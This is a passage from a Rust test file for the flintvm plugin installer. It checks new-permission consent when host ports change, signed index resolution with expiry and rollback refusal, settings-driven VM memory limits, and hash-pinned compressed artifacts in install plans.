    assert!(flintvm_plugin::plan::new_grants(&old, &smaller).is_empty());
}

/// A new or changed host port is a new grant on upgrade; dropping one is not.
#[test]
fn a_new_host_port_needs_consent_again() {
    let env = Env::new();
    let sets = vec![("host_name".to_string(), "studio".to_string())];
    let key = env.public("hatchway-publisher");
    let plan = |text: &str| {
        env.publish_signed(
            "/hatchway/plugin.toml",
            text,
            &env.world.sign("hatchway-publisher", text.as_bytes()),
        );
        env.resolve(&env.request(HATCHWAY_URL, Some(&key), &sets))
            .unwrap()
            .plan
    };
    let text = env.read("hatchway/plugin.toml");
    let old = plan(&text);
    let changed = plan(&text.replace("host_ports = [11435]", "host_ports = [11436]"));
    assert_eq!(
        flintvm_plugin::plan::new_grants(&old, &changed),
        ["boxes can reach host port 11436 on this Mac"]
    );
    let more = plan(&text.replace("host_ports = [11435]", "host_ports = [11435, 8080]"));
    assert_eq!(
        flintvm_plugin::plan::new_grants(&old, &more),
        ["boxes can reach host port 8080 on this Mac"]
    );
    let fewer = plan(&text.replace("host_ports = [11435]\n", ""));
    assert!(flintvm_plugin::plan::new_grants(&old, &fewer).is_empty());
}

/// The built-in index, served by the fixture server at its real URL, with
/// only its key overridden (what FLINTVM_PLUGIN_INDEX_KEY alone does).
#[test]
fn the_builtin_index_resolves_names_and_says_where_from() {
    let env = Env::new();
    let key = PublicKey::parse(&env.public("fixture-index")).unwrap();
    let publish = |text: &str| {
        env.world
            .server
            .put("/plugins/index.toml", text.as_bytes().to_vec());
        env.world.server.put(
            "/plugins/index.toml.minisig",
            env.world.sign("fixture-index", text.as_bytes()),
        );
    };
    let builtin = IndexSource::builtin(Some(key));
    assert_eq!(
        builtin.location,
        "https://flint.hatchway.run/plugins/index.toml"
    );
    let sets = vec![("host_name".to_string(), "studio".to_string())];
    let req = |src: &IndexSource| {
        let mut r = env.request("hatchway", None, &sets);
        r.index = Some(src.clone());
        r
    };

    // Unreachable (the host maps to a closed port): a clear index_unavailable.
    let closed = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let dead = closed.local_addr().unwrap();
    drop(closed);
    let offline = HttpsFetcher::new(&FetchOptions {
        ca_pem: Some(std::fs::read(&env.world.tls.ca_file).unwrap()),
        resolve: vec![ResolveOverride {
            host: "flint.hatchway.run".into(),
            port: 443,
            addr: dead,
        }],
    })
    .unwrap();
    let err = flintvm_plugin::resolve(&req(&builtin), &offline, &mut |_| {}).unwrap_err();
    assert_eq!(err.code, "index_unavailable", "{err}");
    assert!(
        err.message
            .starts_with("cannot reach the flintvm index (flint.hatchway.run): "),
        "{err}"
    );

    publish(&env.read("index.toml"));
    let out = env.resolve(&req(&builtin)).unwrap();
    let idx = out.plan.source.index.as_ref().unwrap();
    assert_eq!(
        idx.label.as_deref(),
        Some("the flintvm index (flint.hatchway.run)")
    );
    let text = flintvm_plugin::render::full(
        &out.plan,
        &out.digest,
        &flintvm_plugin::render::Style { home: None },
    );
    assert!(
        text.contains("from the flintvm index (flint.hatchway.run) v4"),
        "{text}"
    );

    // Expired and rolled back: named and refused.
    publish(
        &env.read("index.toml")
            .replace("2099-12-31T00:00:00Z", "2020-01-01T00:00:00Z"),
    );
    let err = fails(&env, env.resolve(&req(&builtin)), "index_expired");
    assert!(
        err.message
            .starts_with("the flintvm index (flint.hatchway.run): the plugin index expired"),
        "{err}"
    );
    publish(&env.read("index.toml"));
    std::fs::create_dir_all(env.data_dir().join("plugins")).unwrap();
    std::fs::write(
        env.data_dir().join("plugins/index-state.json"),
        r#"{"version": 9}"#,
    )
    .unwrap();
    let err = env.resolve(&req(&builtin)).unwrap_err();
    assert_eq!(err.code, "index_rollback");
    assert!(err.message.contains("older than version 9"), "{err}");

    // A build without its index key fails clearly, and only for names.
    if flintvm_plugin::index_key::default_key().is_err() {
        let keyless = IndexSource::builtin(None);
        assert!(keyless.key.is_none());
        let err = env.resolve(&req(&keyless)).unwrap_err();
        assert_eq!(err.code, "index_unavailable");
        assert_eq!(err.message, "no default index key configured in this build");
    }
}

/// `max_total_mem_mib = "${config.max_mem}"`: a --set value flows into the
/// limit (and the grants), and values outside the setting's bounds are
/// refused like any other setting.
#[test]
fn vm_limits_follow_settings() {
    let env = Env::new();
    let key = env.public("hatchway-publisher");
    let plan = |sets: &[(&str, &str)]| {
        let sets: Vec<(String, String)> = sets
            .iter()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect();
        env.resolve(&env.request(HATCHWAY_URL, Some(&key), &sets))
    };
    let p = plan(&[("host_name", "studio"), ("max_mem", "8192")])
        .unwrap()
        .plan;
    assert_eq!(p.vms.as_ref().unwrap().max_total_mem_mib, 8192);
    assert!(flintvm_plugin::plan::grants(&p).contains("up to 8192 MiB of VM memory"));
    let e = plan(&[("host_name", "studio"), ("max_mem", "65536")]).unwrap_err();
    assert_eq!(e.code, "setting_invalid", "{e}");
}

/// A compressed `kind = "file"` artifact used as `${artifact.ID}`: the plan
/// pins both files and the mode, argv gets the installed path, the summary
/// shows the download and installed totals, and `--plan` verifies it all
/// (decompressing in its temporary directory). An older flintvm says it is
/// too old instead of listing fields it doesn't know.
#[test]
fn compressed_file_artifacts_in_the_plan() {
    let env = Env::new();
    let tool: Vec<u8> = (0..200_000u32).map(|i| (i % 251) as u8).collect();
    let zst = zstd::encode_all(&tool[..], 3).unwrap();
    let sha = flintvm_plugin::trust::sha256_hex;
    env.world
        .server
        .put("/hello-agent/artifacts/tool.zst", zst.clone());
    let text = env
        .read("hello-agent/plugin.toml")
        .lines()
        .map(|l| {
            if l.starts_with("min_flintvm = ") {
                format!(
                    "min_flintvm = \"{}\"",
                    flintvm_plugin::manifest::ARTIFACT_FEATURES_SINCE
                )
            } else {
                l.to_string()
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
        .replace(
            "[config.title]",
            &format!(
                "[[artifacts]]\nid = \"tool\"\nkind = \"file\"\ntarget = \"aarch64-unknown-linux-musl\"\n\
                 url = \"https://hello.example/hello-agent/artifacts/tool.zst\"\ncompression = \"zstd\"\n\
                 sha256 = \"{}\"\nsize = {}\ndownload_sha256 = \"{}\"\ndownload_size = {}\nmode = \"0555\"\n\n[config.title]",
                sha(&tool),
                tool.len(),
                sha(&zst),
                zst.len()
            ),
        )
        .replace(
            "args = [\"serve\", \"--config\", \"${config_dir}/hello.toml\"]",
            "args = [\"serve\", \"--config\", \"${config_dir}/hello.toml\", \"--tool\", \"${artifact.tool}\"]",
        );
    env.publish("/hello-agent/plugin.toml", &text, "hello-publisher");
    let key = env.public("hello-publisher");

    let mut req = env.request(HELLO_URL, Some(&key), &[]);
    let current = req.flintvm_version;
    req.flintvm_version = "0.3.7"; // set-version: keep
    let e = env.resolve(&req).unwrap_err();
    assert_eq!(e.code, "flintvm_too_old", "{e}");

    req.flintvm_version = current;
    let out = env.resolve(&req).unwrap();
    let v = out.verified.iter().find(|v| v.id == "tool").unwrap();
    assert_eq!(
        (v.bytes, v.detected.as_str()),
        (tool.len() as u64, "file, 200000 bytes")
    );
    let a = out.plan.artifacts.iter().find(|a| a.id == "tool").unwrap();
    assert_eq!(
        (a.compression, a.download_size, a.mode.as_str()),
        (Some("zstd"), Some(zst.len() as u64), "0555")
    );
    let argv = &out.plan.agents[0].argv;
    assert!(
        argv.last()
            .unwrap()
            .ends_with("plugins/hello-agent/releases/3/tool"),
        "{argv:?}"
    );
    let file = out.plan.files.iter().find(|f| f.kind == "file").unwrap();
    assert_eq!(file.mode, "0555");
    let style = flintvm_plugin::render::Style { home: None };
    let summary = flintvm_plugin::render::summary(&out.plan, &style);
    assert!(summary.contains("once installed"), "{summary}");
    assert!(
        summary.contains("tool: file, 200000 bytes, sha256 ")
            && summary.contains("mode 0555 (executable on this Mac)")
            && summary.contains("zstd"),
        "{summary}"
    );
    env.assert_nothing_staged();
}
